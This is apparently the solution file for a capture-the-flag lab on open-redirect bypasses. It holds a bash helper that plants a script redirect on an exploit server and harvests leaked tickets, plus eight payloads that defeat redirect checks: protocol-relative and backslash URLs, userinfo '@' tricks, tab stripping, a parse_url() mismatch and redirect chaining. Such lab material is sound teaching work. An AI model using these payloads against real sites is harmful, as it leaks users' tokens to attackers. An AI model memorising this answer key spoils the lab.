# Solutions · Open redirect (Usher)

Spoilers. Flags are random for every new container, so this file shows the link that gets
each ticket. `tests/solve.py` does the same with the lab's own browser.

App: `http://127.0.0.1:8360` · Exploit server: `http://localhost:8361`

For every door the page to store on the exploit server is the same, with another link in it:

```html
<script>location = 'http://127.0.0.1:8360/go/DOOR?next=NEXT'</script>
```

Store it, send the regular of the door to it, and read the log: the request that arrives has
`ticket=FLAG{…}` in it. Write `NEXT` URL-encoded when it has `\`, a tab, `?` or `&` in it.

From a terminal:

```bash
B=http://127.0.0.1:8360; E=http://localhost:8361
send() {
  curl -s -o /dev/null $E/_/save -d 'path=/go' --data-urlencode "body=<script>location = '$B/go/$2?next=$(python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$3")'</script>"
  curl -s -o /dev/null $E/_/deliver -d "victim=$1" -d 'path=/go'
  sleep 8; curl -s $E/_/state.json | grep -o 'FLAG%7B[^%]*%7D' | sort -u | sed 's/%7B/{/; s/%7D/}/'
}
```

| # | Door | Regular | The check | `next` |
|---|------|---------|-----------|--------|
| 1 | The foyer | ada | none | `http://localhost:8361/in` |
| 2 | The stalls | bram | starts with `/` | `//localhost:8361/in` |
| 3 | The circle | cleo | starts with `/`, not with `//` | `/\localhost:8361/in` |
| 4 | The bar | dov | contains `127.0.0.1:8360` | `http://localhost:8361/in?127.0.0.1:8360` |
| 5 | The box office | esme | starts with `http://127.0.0.1:8360` | `http://127.0.0.1:8360@localhost:8361/in` |
| 6 | The gallery | finn | starts with `/`, no `//`, no `\` | `/`, a tab, `/localhost:8361/in` |
| 7 | The stage door | gwen | `parse_url()`: host and port | `http://localhost:8361\@127.0.0.1:8360/in` |
| 8 | The royal box | hana | `/` and a letter | `/out?to=http://localhost:8361/in` |

---

## 1 · The foyer

```bash
send ada anywhere 'http://localhost:8361/in'
```

## 2 · The stalls

```bash
send bram relative '//localhost:8361/in'
```

`//host/path` has no scheme: the browser keeps `http:` and goes to that host.

## 3 · The circle

```bash
send cleo backslash '/\localhost:8361/in'
```

For the check the address starts with `/\`. For the browser a backslash is a slash, so it is
`//localhost:8361/in`.

## 4 · The bar

```bash
send dov contains 'http://localhost:8361/in?127.0.0.1:8360'
```

## 5 · The box office

```bash
send esme prefix 'http://127.0.0.1:8360@localhost:8361/in'
```

Before the `@` it is a user name and a password. The host is what comes after.

## 6 · The gallery

```bash
send finn tab "$(printf '/\t/localhost:8361/in')"
```

The door sees a slash, a tab and a slash: no `//` anywhere. Browsers take tabs out of an
address before they read it, and what is left is `//localhost:8361/in`.

## 7 · The stage door

```bash
send gwen parser 'http://localhost:8361\@127.0.0.1:8360/in'
```

`parse_url()` reads `localhost` as a user name, `8361\` as a password and `127.0.0.1:8360` as
the host: approved. The browser reads the backslash as a slash, which ends the host: it goes
to `localhost:8361` and asks for `/@127.0.0.1:8360/in?ticket=…`.

## 8 · The royal box

```bash
send hana chain '/out?to=http://localhost:8361/in'
```

The door's check is right, and `/out?to=…` is a page of this site. The door sends Hana to
`/out?to=http://localhost:8361/in&ticket=…`. `/out` is the click counter of an old newsletter:
it redirects to `to` and passes the rest of the query string along, ticket included.
